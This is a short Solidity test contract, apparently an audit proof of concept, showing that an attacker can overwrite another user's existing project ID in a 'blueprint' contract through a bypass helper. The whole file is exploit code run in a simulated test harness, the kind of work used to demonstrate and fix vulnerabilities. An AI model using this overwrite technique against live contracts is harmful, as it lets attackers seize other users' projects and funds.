// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_533_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        address alice = vm.addr(0xA11CE);
        address attacker = vm.addr(0xB0B);
        _victim(alice);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        bytes32 pid = keccak256("project1");
        vm.prank(alice);
        blueprint.createProjectIDAndDeploymentRequest(pid, "proposal", "https://example.com");

        bytes memory data = abi.encodeWithSelector(
            blueprint.createProjectIDAndProposalRequest.selector,
            pid,
            "x",
            "url"
        );
        bool ok = _bypass("overwriteExistingProject", address(blueprint), data);
        assertTrue(ok, "overwrite failed");
    }
}
